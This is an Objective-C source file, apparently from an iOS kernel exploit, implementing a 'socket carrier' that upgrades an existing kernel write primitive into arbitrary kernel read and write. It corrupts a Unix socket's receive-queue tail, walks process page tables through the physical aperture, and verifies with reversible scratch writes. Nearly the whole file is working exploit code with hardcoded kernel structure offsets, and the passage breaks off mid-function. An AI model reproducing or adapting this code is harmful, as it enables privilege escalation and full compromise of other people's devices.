#import "krw_internal.h"

#import <errno.h>
#import <limits.h>
#import <string.h>
#import <sys/mman.h>
#import <sys/socket.h>
#import <unistd.h>

static const uint64_t kSocketPageSize = 0x4000ULL;
static const uint64_t kSocketMessageOffset = 0x100ULL;
static const uint64_t kSocketExtentReferenceOffset = 0x200ULL;
static const uint64_t kSocketMarkerOffset = 0x300ULL;
static const uint64_t kSocketReceiveQueueOffset = 0x70ULL;
static const uint64_t kSocketReceiveTailOffset = 0x90ULL;
static const uint64_t kSocketOriginalMarker = UINT64_C(0x4d4255464f524947);
static const uint64_t kSocketChangedMarker = UINT64_C(0x4d4255464348414e);

// These structure offsets are invariant across the 45 validated profiles.
// The profile supplies addresses and fields that differ by kernel build.
static const uint64_t kProcReadOnlyOffset = 0x18ULL;
static const uint64_t kProcFileTableOffset = 0xf8ULL;
static const uint64_t kProcROTaskOffset = 0x8ULL;
static const uint64_t kTaskMapOffset = 0x28ULL;
static const uint64_t kMapPmapOffset = 0x58ULL;
static const uint64_t kFileprocGlobOffset = 0x10ULL;
static const uint64_t kFileglobDataOffset = 0x38ULL;
static const uint64_t kSocketReceiveFlagsOffset = 0xf0ULL;
static const uint64_t kPIDLinkToProcOffset = 0xa0ULL;
static const uint64_t kPIDLinkToPIDOffset = 0x40ULL;
enum {
    kSocketFirstLinkWord = 3,
    kSocketReceiveTailWord = 4,
    kSocketAllQueueWordsMask = (1U << KRWSocketQueueWordCount) - 1,
};

static BOOL socket_pointer_is_valid(uint64_t value, uint32_t bits) {
    const uint64_t canonical = krw_canonical_pointer(value, bits);
    const uint64_t access = krw_access_pointer(value, bits);
    uint64_t top = canonical >> 32;
    BOOL inRange = bits == 39 ? top >= UINT64_C(0xffffff80) && top <= UINT64_C(0xfffffffe) : top >= UINT64_C(0xfffffc00) && top <= UINT64_C(0xfffffffe);
    return canonical && canonical != UINT64_MAX && value == access && inRange;
}

// A 42-bit physical-aperture address starts with 0xfffffd and has no heap tag.
// Keep it intact; the page-table walk and marker readback prove the mapping.
static BOOL socket_is_aperture_pointer(uint64_t value, uint32_t bits) {
    return bits == 42 && value != 0 && value != UINT64_MAX && (value >> 40) == UINT64_C(0xfffffd);
}

static uint64_t socket_mapping_pointer(uint64_t raw, uint32_t bits) {
    return socket_is_aperture_pointer(raw, bits) ? raw : krw_access_pointer(raw, bits);
}

static BOOL socket_mapping_pointer_is_valid(uint64_t value, uint32_t bits) {
    return socket_is_aperture_pointer(value, bits) || socket_pointer_is_valid(value, bits);
}

// A one-time receive-tail change makes this locked app page the queue message
// header. A peek copies [data, data+length); an append copies
// [data+length, data+extentSize). The exact kernel profile proves this layout.
typedef struct {
    uint64_t next;
    uint64_t nextPacket;
    uint64_t data;
    int32_t length;
    uint16_t type;
    uint16_t flags;
    uint64_t extentData;
    uint64_t extentFree;
    uint32_t extentSize;
    uint32_t extentPadding;
    uint64_t extentArgument;
    uint64_t extentReference;
} KRWSocketMessageHeader;
_Static_assert(sizeof(KRWSocketMessageHeader) == 0x48, "socket message header size");
_Static_assert(offsetof(KRWSocketMessageHeader, data) == 0x10, "socket message data offset");
_Static_assert(offsetof(KRWSocketMessageHeader, extentReference) == 0x40, "socket message reference offset");

// The socket copies exactly size bytes at address. A receive uses length=size;
// a send uses length=0 so the append fills that same range.
static void socket_set_range(KRWSocketMessageHeader* message, uint64_t address, uint32_t size, int32_t length) {
    message->data = address;
    message->extentData = address;
    message->extentSize = size;
    message->length = length;
    __sync_synchronize();
}

static ssize_t socket_read_range(KRWSocketMessageHeader* message, int fd, uint64_t address, void* output, uint32_t size, int flags) {
    socket_set_range(message, address, size, (int32_t)size);
    return recv(fd, output, size, flags);
}

static ssize_t socket_write_range(KRWSocketMessageHeader* message, int fd, uint64_t address, const void* input, uint32_t size, int flags) {
    socket_set_range(message, address, size, 0);
    return send(fd, input, size, flags);
}

static BOOL socket_restore_queue(KRWSocketMessageHeader* message, const int fds[2], uint64_t socket, const uint64_t saved[KRWSocketQueueWordCount], int flags) {
    uint64_t final[KRWSocketQueueWordCount];
    memcpy(final, saved, sizeof(final));
    final[0] = (saved[0] & UINT64_C(0xffffffff00000000)) | (uint32_t)(0U - (uint32_t)sizeof(final));
    if (socket_write_range(message, fds[0], socket + kSocketReceiveQueueOffset, final, sizeof(final), flags) != sizeof(final)) return NO;
    uint8_t unused = 0;
    return recv(fds[1], &unused, 1, MSG_DONTWAIT) == -1 && (errno == EAGAIN || errno == EWOULDBLOCK);
}

// Each XNU-owned range maps pageCount 16 KiB pages from physicalStart to
// virtualStart. Each page-table level can use a different range.
typedef struct {
    uint64_t physicalStart;
    uint64_t virtualStart;
    uint64_t pageCount;
} KRWApertureRange;

// This is one view of XNU's physical-aperture table. Each cached range maps
// `pageCount` 16 KiB physical pages to kernel virtual byte addresses. XNU owns
// the table. Socket setup owns this cache only while it maps the app page.
typedef struct {
    uint32_t vaBits;
    uint64_t table;
    unsigned rangeCount;
    KRWApertureRange ranges[64];
} KRWApertureMap;

// Socket setup owns these app resources until the queue is either published
// to KRWContext or restored. Kernel addresses are byte addresses. The changed
// queue mask marks which of the six 64-bit words may need ANE rollback.
typedef struct {
    uint32_t vaBits;
    int fds[2];
    void* page;
    BOOL pageLocked;
    uint64_t pageAlias;
    uint64_t selfProc;
    uint64_t kernelSocket;
    uint64_t savedQueue[KRWSocketQueueWordCount];
    uint64_t scratchAddress;
    uint64_t scratchBaseline;
    BOOL scratchNeedsRestore;
    unsigned changedQueueMask;
} KRWSocketSetup;

typedef BOOL (^KRWSocketFail)(NSString* message);
typedef BOOL (^KRWSocketReadWord)(uint64_t address, uint64_t* value, NSString* label);
typedef BOOL (^KRWSocketReadPointer)(uint64_t address, uint64_t* value, NSString* label);

// Return 1 when this range contains `physical`, 0 when it does not, and -1
// when the kernel table is malformed or cannot be read.
static NSInteger socket_try_aperture_range(KRWApertureMap* map, unsigned index, uint64_t physical, uint64_t* alias, KRWSocketReadWord readWord, KRWSocketFail fail) {
    const uint64_t pageSize = kSocketPageSize;
    KRWApertureRange* range = &map->ranges[index];
    uint64_t entry = 0, lastField = 0;
    if (__builtin_add_overflow(map->table, (uint64_t)index * 24, &entry) || __builtin_add_overflow(entry, 16, &lastField) || !socket_pointer_is_valid(entry, map->vaBits) ||
        !socket_pointer_is_valid(lastField, map->vaBits)) {
        fail(@"physical-aperture table entry is invalid");
        return -1;
    }
    if (!range->pageCount) {
        uint64_t count = 0;
        if (!readWord(entry, &range->physicalStart, @"physical-aperture range start") || !readWord(lastField, &count, @"physical-aperture page count")) return -1;
        if (count > UINT32_MAX) {
            fail(@"physical-aperture page count does not fit");
            return -1;
        }
        range->pageCount = (uint32_t)count;
    }

    uint64_t span = 0, physicalEnd = 0;
    if (!range->physicalStart || (range->physicalStart & (pageSize - 1)) || !range->pageCount || range->pageCount > 0x100000 || __builtin_mul_overflow(range->pageCount, pageSize, &span) ||
        __builtin_add_overflow(range->physicalStart, span, &physicalEnd)) {
        fail(@"physical-aperture range bounds are invalid");
        return -1;
    }
    if (physical < range->physicalStart || physical >= physicalEnd) return 0;

    if (!range->virtualStart) {
        uint64_t raw = 0;
        if (!readWord(entry + 8, &raw, @"physical-aperture mapped start")) return -1;
        range->virtualStart = socket_mapping_pointer(raw, map->vaBits);
        if (!socket_mapping_pointer_is_valid(range->virtualStart, map->vaBits)) {
            fail(@"physical-aperture mapped start is invalid");
            return -1;
        }
    }

    uint64_t virtualEnd = 0, mapped = 0;
    if ((range->virtualStart & (pageSize - 1)) || __builtin_add_overflow(range->virtualStart, span, &virtualEnd) ||
        __builtin_add_overflow(range->virtualStart, physical - range->physicalStart, &mapped) || !socket_mapping_pointer_is_valid(mapped, map->vaBits) ||
        !socket_mapping_pointer_is_valid(virtualEnd - 1, map->vaBits)) {
        fail(@"physical-aperture mapped range is invalid");
        return -1;
    }
    *alias = mapped;
    return 1;
}

static BOOL socket_map_physical_page(const KRWKernelLayout* layout, uint64_t slide, KRWApertureMap* map, uint64_t physical, uint64_t* alias, KRWSocketReadWord readWord,
                                     KRWSocketReadPointer readPointer, KRWSocketFail fail) {
    if (!physical || (physical & (kSocketPageSize - 1))) return fail(@"physical-aperture target is not a 16 KiB page");
    NSInteger found = socket_try_aperture_range(map, 0, physical, alias, readWord, fail);
    if (found != 0) return found > 0;
    if (!map->rangeCount) {
        uint64_t countPointer = 0, count = 0;
        if (!readPointer(layout->socketApertureCountPointer + slide, &countPointer, @"physical-aperture range count") || !readWord(countPointer, &count, @"physical-aperture live range count")) {
            return NO;
        }
        if (!count || count > 64) return fail(@"physical-aperture range count is invalid");
        map->rangeCount = (unsigned)count;
    }
    for (unsigned index = 1; index < map->rangeCount; ++index) {
        found = socket_try_aperture_range(map, index, physical, alias, readWord, fail);
        if (found != 0) return found > 0;
    }
    return fail(@"physical page is absent from aperture ranges");
}

static BOOL socket_open_resources(KRWSocketSetup* setup, KRWSocketFail fail) {
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, setup->fds) != 0) {
        return fail([NSString stringWithFormat:@"Unix socket pair failed: %s", strerror(errno)]);
    }

    uint8_t emptyByte = 0;
    if (recv(setup->fds[1], &emptyByte, 1, MSG_DONTWAIT) != -1 || (errno != EAGAIN && errno != EWOULDBLOCK)) {
        return fail(@"new Unix receive queue is not empty");
    }

    int lowWater = 0;
    int highWater = 0;
    socklen_t lowWaterSize = sizeof(lowWater);
    socklen_t highWaterSize = sizeof(highWater);
    int lowStatus = getsockopt(setup->fds[1], SOL_SOCKET, SO_RCVLOWAT, &lowWater, &lowWaterSize);
    int highStatus = getsockopt(setup->fds[1], SOL_SOCKET, SO_RCVBUF, &highWater, &highWaterSize);

    // XNU initializes the receive memory limit to eight times its byte limit.
    const int wasteFactor = 8;
    if (lowStatus || highStatus || lowWaterSize != sizeof(lowWater) || highWaterSize != sizeof(highWater) || lowWater != 1 || highWater < 64 || highWater > 0x100000 ||
        highWater > INT32_MAX / wasteFactor) {
        return fail([NSString stringWithFormat:@"receive limits are invalid: low=%d high=%d", lowWater, highWater]);
    }
    setup->savedQueue[0] = (uint64_t)(uint32_t)highWater << 32;
    setup->savedQueue[1] = (uint64_t)(uint32_t)(highWater * wasteFactor) << 32;
    setup->savedQueue[2] = (uint64_t)(uint32_t)lowWater << 32;

    setup->page = mmap(NULL, kSocketPageSize, PROT_READ | PROT_WRITE, MAP_ANON | MAP_PRIVATE, -1, 0);
    if (setup->page == MAP_FAILED || ((uintptr_t)setup->page & (kSocketPageSize - 1))) {
        return fail(@"socket carrier could not allocate an aligned page");
    }
    if (mlock(setup->page, kSocketPageSize) != 0) {
        return fail([NSString stringWithFormat:@"socket carrier could not lock its page: %s", strerror(errno)]);
    }
    setup->pageLocked = YES;
    memset(setup->page, 0, kSocketPageSize);
    *(uint64_t*)((uint8_t*)setup->page + kSocketMarkerOffset) = kSocketOriginalMarker;
    return YES;
}

static BOOL socket_find_self_process(const KRWKernelLayout* layout, uint64_t slide, uint32_t vaBits, KRWSocketReadWord readWord, uint64_t* selfProc, KRWSocketFail fail) {
    uint64_t descriptor = 0;
    if (!readWord(layout->socketPIDHashDescriptor + slide, &descriptor, @"process hash descriptor")) return NO;

    unsigned shift = (unsigned)((descriptor >> 48) & 0xff);
    if (shift < 32 || shift > 63) return fail(@"process hash descriptor has an invalid shift");
    uint64_t mask = UINT64_MAX >> shift;
    uint64_t hashTable = krw_access_pointer(descriptor, vaBits);
    uint64_t index = krw_pid_hash((uint32_t)getpid()) & mask;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0 || !socket_pointer_is_valid(hashTable, vaBits) || (hashTable & 7) != 0 || index > mask) {
        return fail(@"process hash bucket is outside its guarded table");
    }

    uint64_t rawLink = 0;
    if (!readWord(hashTable + index * sizeof(uint64_t), &rawLink, @"process hash bucket")) return NO;
    for (unsigned depth = 0; depth < 16 && rawLink; ++depth) {
        uint64_t link = krw_access_pointer(rawLink, vaBits);
        uint64_t pidWord = 0;
        if (!socket_pointer_is_valid(link, vaBits) || (link & 7) != 0 || link < kPIDLinkToProcOffset || !readWord(link - kPIDLinkToPIDOffset, &pidWord, @"process hash PID")) {
            break;
        }
        if ((uint32_t)pidWord == (uint32_t)getpid()) {
            *selfProc = link - kPIDLinkToProcOffset;
            return YES;
        }
        if (!readWord(link, &rawLink, @"process hash collision link")) return NO;
    }
    return fail(@"app PID is absent from its process hash bucket");
}

static BOOL socket_map_user_page(const KRWKernelLayout* layout, uint64_t slide, const KRWSocketSetup* setup, KRWSocketReadWord readWord, KRWSocketReadPointer readPointer, uint64_t* pageAlias,
                                 KRWSocketFail fail) {
    // The app supplies one locked 16 KiB page. XNU owns its three page-table
    // entries and physical-aperture ranges. Walk those tables, convert the
    // leaf physical page to a kernel address, then read the app marker there.
    const uint64_t pageMask = kSocketPageSize - 1;
    const uint64_t tableMask = UINT64_C(0x0000ffffffffc000);
    const unsigned shifts[3] = {36, 25, 14};
    const uint64_t indexMasks[3] = {
        setup->vaBits == 42 ? UINT64_C(0x3f) : UINT64_C(0x7),
        UINT64_C(0x7ff),
        UINT64_C(0x7ff),
    };

    uint64_t procRO = 0;
    uint64_t task = 0;
    uint64_t map = 0;
    uint64_t pmap = 0;
    uint64_t rootVA = 0;
    uint64_t rootPA = 0;
    if (!readPointer(setup->selfProc + kProcReadOnlyOffset, &procRO, @"process read-only data") || !readPointer(procRO + kProcROTaskOffset, &task, @"app task") ||
        !readPointer(task + kTaskMapOffset, &map, @"app map") || !readPointer(map + kMapPmapOffset, &pmap, @"app pmap") || !readWord(pmap, &rootVA, @"app page-table root") ||
        !readWord(pmap + 8, &rootPA, @"app physical page-table root")) {
        return NO;
    }

    uint64_t rawRootVA = rootVA;
    rootVA = socket_mapping_pointer(rawRootVA, setup->vaBits);
    if (!socket_mapping_pointer_is_valid(rootVA, setup->vaBits) || !rootPA || (rootVA & pageMask) != (rootPA & pageMask)) {
        return fail([NSString stringWithFormat:@"app page-table root is invalid raw=%@ access=%@ physical=%@ offsets=%#llx/%#llx va_bits=%u", krw_hex(rawRootVA), krw_hex(rootVA), krw_hex(rootPA),
                                               rootVA & pageMask, rootPA & pageMask, setup->vaBits]);
    }

    uint64_t apertureTable = 0;
    if (!readPointer(layout->socketApertureTablePointer + slide, &apertureTable, @"physical-aperture table")) return NO;

    KRWApertureMap aperture = {.vaBits = setup->vaBits, .table = apertureTable};

    uint64_t table = rootVA;
    uint64_t leaf = 0;
    for (unsigned level = 0; level < 3; ++level) {
        uint64_t tableIndex = ((uintptr_t)setup->page >> shifts[level]) & indexMasks[level];
        if (!readWord(table + tableIndex * sizeof(uint64_t), &leaf, @"app page-table entry")) return NO;
        if ((leaf & 3) != 3) return fail(@"app page-table entry is invalid");
        if (level < 2 && !socket_map_physical_page(layout, slide, &aperture, leaf & tableMask, &table, readWord, readPointer, fail)) return NO;
    }

    if (!socket_map_physical_page(layout, slide, &aperture, leaf & tableMask, pageAlias, readWord, readPointer, fail)) return NO;
    uint64_t observed = 0;
    if (!readWord(*pageAlias + kSocketMarkerOffset, &observed, @"shared-page marker")) return NO;
    return observed == kSocketOriginalMarker ? YES : fail(@"shared-page alias marker did not match");
}

static BOOL socket_find_kernel_socket(const KRWKernelLayout* layout, uint64_t slide, KRWSocketSetup* setup, KRWSocketReadWord readWord, KRWSocketReadPointer readPointer, KRWSocketFail fail) {
    uint64_t fileTable = 0;
    uint64_t fileproc = 0;
    uint64_t fileglob = 0;
    uint64_t slot = 0;
    if (!readPointer(setup->selfProc + kProcFileTableOffset, &fileTable, @"process file table") || __builtin_mul_overflow((uint64_t)setup->fds[1], 8ULL, &slot) ||
        __builtin_add_overflow(fileTable, slot, &slot) || !readPointer(slot, &fileproc, @"receive fileproc") || !readPointer(fileproc + kFileprocGlobOffset, &fileglob, @"receive fileglob") ||
        !readPointer(fileglob + kFileglobDataOffset, &setup->kernelSocket, @"receive socket")) {
        return fail(@"receive descriptor chain is invalid");
    }

    uint64_t flagsAndIdeal = 0;
    uint64_t socketDebug = 0;
    if (!readWord(setup->kernelSocket + kSocketReceiveFlagsOffset, &flagsAndIdeal, @"receive buffer flags") || !readWord(layout->socketDebug + slide, &socketDebug, @"socket debug setting")) return NO;
    if ((uint32_t)socketDebug != 0 || ((uint32_t)flagsAndIdeal & 0x104) != 0x104 || ((uint32_t)flagsAndIdeal & 0x1000) != 0) {
        return fail(@"receive queue cannot use message compression");
    }
    return YES;
}

static BOOL socket_install_and_verify(KRWContext* context, KRWSocketSetup* setup, KRWSocketFail fail) {
    KRWSocketMessageHeader* message = (KRWSocketMessageHeader*)((uint8_t*)setup->page + kSocketMessageOffset);
    message->type = 1;   // MT_DATA: ordinary socket payload.
    message->flags = 1;  // M_EXT: data has a separate extent.
    message->extentReference = setup->pageAlias + kSocketExtentReferenceOffset;
    socket_set_range(message, setup->kernelSocket + kSocketReceiveQueueOffset, sizeof(setup->savedQueue), 0);
    // ANE changes only the tail. The next send installs all six queue words.
    setup->changedQueueMask |= 1U << kSocketReceiveTailWord;
    if (![context write64MaxAtAddress:setup->kernelSocket + kSocketReceiveTailOffset value:setup->pageAlias + kSocketMessageOffset loadResult:NULL]) {
        return fail([NSString stringWithFormat:@"receive tail install failed: %@", context.errorMessage]);
    }

    uint64_t installQueue[KRWSocketQueueWordCount];
    memcpy(installQueue, setup->savedQueue, sizeof(installQueue));
    for (unsigned link = kSocketFirstLinkWord; link < KRWSocketQueueWordCount; ++link) installQueue[link] = setup->pageAlias + kSocketMessageOffset;
    setup->changedQueueMask = kSocketAllQueueWordsMask;
    if (socket_write_range(message, setup->fds[0], setup->kernelSocket + kSocketReceiveQueueOffset, installQueue, sizeof(installQueue), MSG_DONTWAIT) != sizeof(installQueue)) {
        return fail(@"socket did not install the complete receive queue");
    }

    // Normalize the first 48-byte append to the steady eight-byte count.
    if (socket_write_range(message, setup->fds[0], setup->kernelSocket + kSocketReceiveQueueOffset, setup->savedQueue, 8, MSG_DONTWAIT) != 8) {
        return fail(@"socket did not set its eight-byte receive count");
    }

    uint64_t* marker = (uint64_t*)((uint8_t*)setup->page + kSocketMarkerOffset);
    uint64_t value = 0;
    const uint64_t markerAddress = setup->pageAlias + kSocketMarkerOffset;
    if (socket_read_range(message, setup->fds[1], markerAddress, &value, sizeof(value), MSG_PEEK | MSG_DONTWAIT) != sizeof(value) || value != kSocketOriginalMarker) {
        return fail([NSString stringWithFormat:@"socket carrier read failed errno=%d value=%@", errno, krw_hex(value)]);
    }
    if (socket_write_range(message, setup->fds[0], markerAddress, &kSocketChangedMarker, sizeof(kSocketChangedMarker), 0) != sizeof(kSocketChangedMarker) || *marker != kSocketChangedMarker) {
        return fail(@"socket carrier did not write the app page");
    }
    if (socket_write_range(message, setup->fds[0], markerAddress, &kSocketOriginalMarker, sizeof(kSocketOriginalMarker), 0) != sizeof(kSocketOriginalMarker) || *marker != kSocketOriginalMarker) {
        return fail(@"socket carrier did not restore the app page");
    }

    // Prove one reversible eight-byte kernel write inside reserved scratch.
    setup->scratchAddress = context.reversibleScratchBase;
    if (!setup->scratchAddress || !krw_is_kernel_address(setup->scratchAddress) || (setup->scratchAddress & 7) != 0) {
        return fail(@"reversible kernel scratch cell is unavailable");
    }
    if (socket_read_range(message, setup->fds[1], setup->scratchAddress, &setup->scratchBaseline, sizeof(setup->scratchBaseline), MSG_PEEK | MSG_DONTWAIT) != sizeof(setup->scratchBaseline)) {
        return fail(@"socket carrier did not read kernel scratch");
    }

    uint64_t scratchChanged = setup->scratchBaseline ^ UINT64_C(0x0101010101010101);
    setup->scratchNeedsRestore = YES;
    if (socket_write_range(message, setup->fds[0], setup->scratchAddress, &scratchChanged, sizeof(scratchChanged), MSG_DONTWAIT) != sizeof(scratchChanged)) {
        return fail(@"socket carrier did not write kernel scratch");
    }
    value = 0;
    if (socket_read_range(message, setup->fds[1], setup->scratchAddress, &value, sizeof(value), MSG_PEEK | MSG_DONTWAIT) != sizeof(value) || value != scratchChanged) {
        return fail(@"socket carrier kernel write did not read back");
    }
    if (socket_write_range(message, setup->fds[0], setup->scratchAddress, &setup->scratchBaseline, sizeof(setup->scratchBaseline), MSG_DONTWAIT) != sizeof(setup->scratchBaseline)) {
        return fail(@"socket carrier did not restore kernel scratch");
    }
    value = 0;
    if (socket_read_range(message, setup->fds[1], setup->scratchAddress, &value, sizeof(value), MSG_PEEK | MSG_DONTWAIT) != sizeof(value) || value != setup->scratchBaseline) {
        return fail(@"socket carrier kernel restore did not read back");
    }
    setup->scratchNeedsRestore = NO;

    // Public writes require a steady eight-byte receive count.
    if (socket_write_range(message, setup->fds[0], setup->kernelSocket + kSocketReceiveQueueOffset, setup->savedQueue, 8, MSG_DONTWAIT) != 8) return fail(@"socket carrier count normalization failed");
    value = 0;
    if (socket_read_range(message, setup->fds[1], markerAddress, &value, 8, MSG_PEEK | MSG_DONTWAIT) != 8 || value != kSocketOriginalMarker) {
        return fail(@"socket carrier normalization read failed");
    }
    return YES;
}

@interface KRWContext (SocketCarrierPrivate)
- (BOOL)installStableSocketCarrier;
@end

@implementation KRWContext (SocketCarrier)

#pragma mark - Socket carrier

- (void)resetSocketCarrierState {
    memset(&_socket, 0, sizeof(_socket));
    _socket.fds[0] = -1;
    _socket.fds[1] = -1;
}

- (BOOL)isStableSocketCarrierActive {
    return _socket.active && _socket.aneStopped && !_socket.faulted && !_socket.queueRestored;
}

- (BOOL)openStableSocketCarrier {
    if (_socket.active) {
        if (_socket.queueRestored) {
            return [self fail:@"socket carrier cleanup is incomplete"];
        }
        return YES;
    }
    return [self installStableSocketCarrier];
}

- (BOOL)installStableSocketCarrier {
    if (!self.ready || !_target.aneSubtype || !_layout.socketPIDHashDescriptor || !_layout.socketApertureCountPointer || !_layout.socketApertureTablePointer || !_layout.socketDebug) {
        return [self fail:@"socket carrier requires a verified derived layout"];
    }

    KRWSocketSetup setup = {
        .vaBits = (_layout.staticKernelBase >> 40) == UINT64_C(0xffffff) ? 39 : 42,
        .fds = {-1, -1},
        .page = MAP_FAILED,
    };
    BOOL passed = NO;
    BOOL queueRestored = NO;
    BOOL readSessionOpen = NO;
    __block NSString* failure = nil;
    __block NSUInteger reads = 0;

    KRWSocketFail fail = ^BOOL(NSString* message) {
      if (!failure) failure = [message copy];
      return NO;
    };
    KRWSocketReadWord readWord = ^BOOL(uint64_t address, uint64_t* value, NSString* label) {
      if (reads >= 256) return fail(@"socket carrier setup reached its 256-read limit");
      if (![self readAtAddress:address output:value size:sizeof(*value)]) {
          return fail([NSString stringWithFormat:@"%@ read failed: %@", label, self.errorMessage]);
      }
      ++reads;
      return YES;
    };
    KRWSocketReadPointer readPointer = ^BOOL(uint64_t address, uint64_t* value, NSString* label) {
      uint64_t raw = 0;
      if (!readWord(address, &raw, label)) return NO;
      *value = krw_access_pointer(raw, setup.vaBits);
      if (!socket_pointer_is_valid(*value, setup.vaBits)) {
          return fail([NSString stringWithFormat:@"%@ is not a kernel pointer: %@", label, krw_hex(raw)]);
      }
      return YES;
    };

    @try {
        do {
            BOOL sessionStarted = [self beginBulkReadSession];
            readSessionOpen = _bulk.active;
            if (!sessionStarted) {
                fail([NSString stringWithFormat:@"socket setup read session failed: %@", self.errorMessage]);
                break;
            }

            [self emit:@"KRW inspecting socket carrier state"];
            if (!socket_open_resources(&setup, fail)) break;
            if (!socket_find_self_process(&_layout, self.slide, setup.vaBits, readWord, &setup.selfProc, fail)) break;
            if (!socket_map_user_page(&_layout, self.slide, &setup, readWord, readPointer, &setup.pageAlias, fail)) break;
            if (!socket_find_kernel_socket(&_layout, self.slide, &setup, readWord, readPointer, fail)) break;

            if (![self endBulkReadSession]) {
                fail([NSString stringWithFormat:@"socket setup read cleanup failed: %@", self.errorMessage]);
                break;
            }
            readSessionOpen = NO;
            if (!socket_install_and_verify(self, &setup, fail)) break;
            passed = YES;
        } while (0);
    } @finally {
        if (readSessionOpen) {
            if (![self endBulkReadSession]) {
                failure = [NSString stringWithFormat:@"%@; setup read cleanup failed: %@", failure ?: @"socket setup failed", self.errorMessage];
            }
        }

        if (setup.scratchNeedsRestore && setup.changedQueueMask == kSocketAllQueueWordsMask && setup.page != MAP_FAILED && setup.fds[0] >= 0 && setup.fds[1] >= 0) {
            KRWSocketMessageHeader* message = (KRWSocketMessageHeader*)((uint8_t*)setup.page + kSocketMessageOffset);
            if (socket_write_range(message, setup.fds[0], setup.scratchAddress, &setup.scratchBaseline, 8, MSG_DONTWAIT) == 8) {
                uint64_t observedScratch = 0;
                setup.scratchNeedsRestore =
                    socket_read_range(message, setup.fds[1], setup.scratchAddress, &observedScratch, 8, MSG_PEEK | MSG_DONTWAIT) != 8 || observedScratch != setup.scratchBaseline;
            }
        }
        if (setup.scratchNeedsRestore) failure = failure ?: @"socket carrier scratch restore failed";

        if (passed && !setup.scratchNeedsRestore) {
            _socket.page = setup.page;
            _socket.fds[0] = setup.fds[0];
            _socket.fds[1] = setup.fds[1];
            _socket.kernelSocket = setup.kernelSocket;
            memcpy(_socket.savedQueue, setup.savedQueue, sizeof(setup.savedQueue));
            _socket.active = YES;
        } else {
            // Restore the queue before any app-owned socket or page is released.
            if (setup.changedQueueMask == kSocketAllQueueWordsMask && setup.page != MAP_FAILED && setup.fds[0] >= 0 && setup.fds[1] >= 0) {
                KRWSocketMessageHeader* message = (KRWSocketMessageHeader*)((uint8_t*)setup.page + kSocketMessageOffset);
                queueRestored = socket_restore_queue(message, setup.fds, setup.kernelSocket, setup.savedQueue, 0);
            }
            if (!queueRestored && setup.changedQueueMask) {
                BOOL repaired = YES;
                for (unsigned index = 0; index < KRWSocketQueueWordCount; ++index) {
                    if (!(setup.changedQueueMask & (1U << index))) continue;
                    uint64_t address = setup.kernelSocket + kSocketReceiveQueueOffset + index * sizeof(uint64_t);
                    BOOL emptyLink = index >= kSocketFirstLinkWord && setup.savedQueue[index] == 0;
                    BOOL wrote = emptyLink ? [self zero64AtAddress:address loadResult:NULL] : [self write64ExactAtAddress:address value:setup.savedQueue[index]];
                    if (!wrote) {
                        repaired = NO;
                        failure = [NSString stringWithFormat:@"socket carrier cleanup failed at field %u: %@", index, self.errorMessage];
                    }
                }
                queueRestored = repaired;
            }
            if (setup.changedQueueMask == 0 || queueRestored) {
                if (setup.fds[0] >= 0) close(setup.fds[0]);
                if (setup.fds[1] >= 0) close(setup.fds[1]);
                if (setup.page != MAP_FAILED) {
                    if (setup.pageLocked) munlock(setup.page, kSocketPageSize);
                    munmap(setup.page, kSocketPageSize);
                }
            } else {
                failure = failure ?: @"socket carrier cleanup retained resources";
            }
        }
    }

    if (!passed || !_socket.active) {
        return [self fail:failure ?: @"stable socket carrier setup failed"];
    }
    return YES;
}

- (BOOL)socketCarrierReadAtAddress:(uint64_t)address output:(void*)output size:(size_t)size {
    if (![self isStableSocketCarrierActive] || !output || size == 0) {
        return [self fail:@"stable socket read has no ready carrier"];
    }
    if (!krw_is_kernel_range(address, size)) {
        return [self fail:@"stable socket read range is invalid"];
    }
    KRWSocketMessageHeader* message = (KRWSocketMessageHeader*)((uint8_t*)_socket.page + kSocketMessageOffset);
    uint8_t* destination = output;
    uint64_t cursor = address;
    size_t remaining = size;
    while (remaining) {
        // Copy at most eight bytes without crossing a 16 KiB page.
        size_t pageLeft = kSocketPageSize - (cursor & (kSocketPageSize - 1));
        size_t amount = MIN(remaining, MIN((size_t)8, pageLeft));
        ssize_t copied = socket_read_range(message, _socket.fds[1], cursor, destination, (uint32_t)amount, MSG_PEEK | MSG_DONTWAIT);
        if (copied != (ssize_t)amount) {
            return [self fail:[NSString stringWithFormat:@"stable socket read copied %zd of %zu bytes at %@ errno=%d", copied, amount, krw_hex(cursor), errno]];
        }
        cursor += amount;
        destination += amount;
        remaining -= amount;
    }
    return YES;
}

- (BOOL)socketCarrierStoreChunkAtAddress:(uint64_t)address input:(const void*)input size:(size_t)size {
    if (![self isStableSocketCarrierActive] || !input || size == 0 || size > 8 || !krw_is_kernel_range(address, size)) {
        return [self fail:@"stable socket store has an invalid chunk"];
    }
    KRWSocketMessageHeader* message = (KRWSocketMessageHeader*)((uint8_t*)_socket.page + kSocketMessageOffset);
    ssize_t written = socket_write_range(message, _socket.fds[0], address, input, (uint32_t)size, MSG_DONTWAIT);
    // Each append raises the count; the second send restores it to eight.
    ssize_t normalized = socket_write_range(message, _socket.fds[0], _socket.kernelSocket + kSocketReceiveQueueOffset, _socket.savedQueue, 8, MSG_DONTWAIT);
    if (written != (ssize_t)size || normalized != 8) {
        return [self fail:[NSString stringWithFormat:@"stable socket store copied %zd of %zu bytes, count reset %zd of 8 at %@ errno=%d", written, size, normalized, krw_hex(address), errno]];
    }
    return YES;
}

- (BOOL)socketCarrierWriteAtAddress:(uint64_t)address input:(const void*)input size:(size_t)size {
    if (![self isStableSocketCarrierActive] || !input || size != sizeof(uint64_t) || (address & 7)) {
        return [self fail:@"stable socket write requires one aligned 64-bit word"];
    }
    uint64_t baseline = 0;
    if (![self socketCarrierReadAtAddress:address output:&baseline size:sizeof(baseline)]) return NO;
    uint64_t observed = 0, requested = 0;
    memcpy(&requested, input, sizeof(requested));
    BOOL stored = [self socketCarrierStoreChunkAtAddress:address input:input size:size] && [self socketCarrierReadAtAddress:address output:&observed size:size] && observed == requested;
    if (stored) return YES;
    NSString* operationError = self.errorMessage;
    BOOL restored = [self socketCarrierStoreChunkAtAddress:address input:&baseline size:size] && [self socketCarrierReadAtAddress:address output:&observed size:size] && observed == baseline;
    if (!restored) _socket.faulted = YES;
    return [self fail:[NSString stringWithFormat:@"stable socket write failed (%@); rollback=%@", operationError, restored ? @"succeeded" : @"failed"]];
}

- (BOOL)closeStableSocketCarrier {
    if (!_socket.active) return YES;
    // Restore all six queue words before closing the socket or app page.
    if (!_socket.queueRestored) {
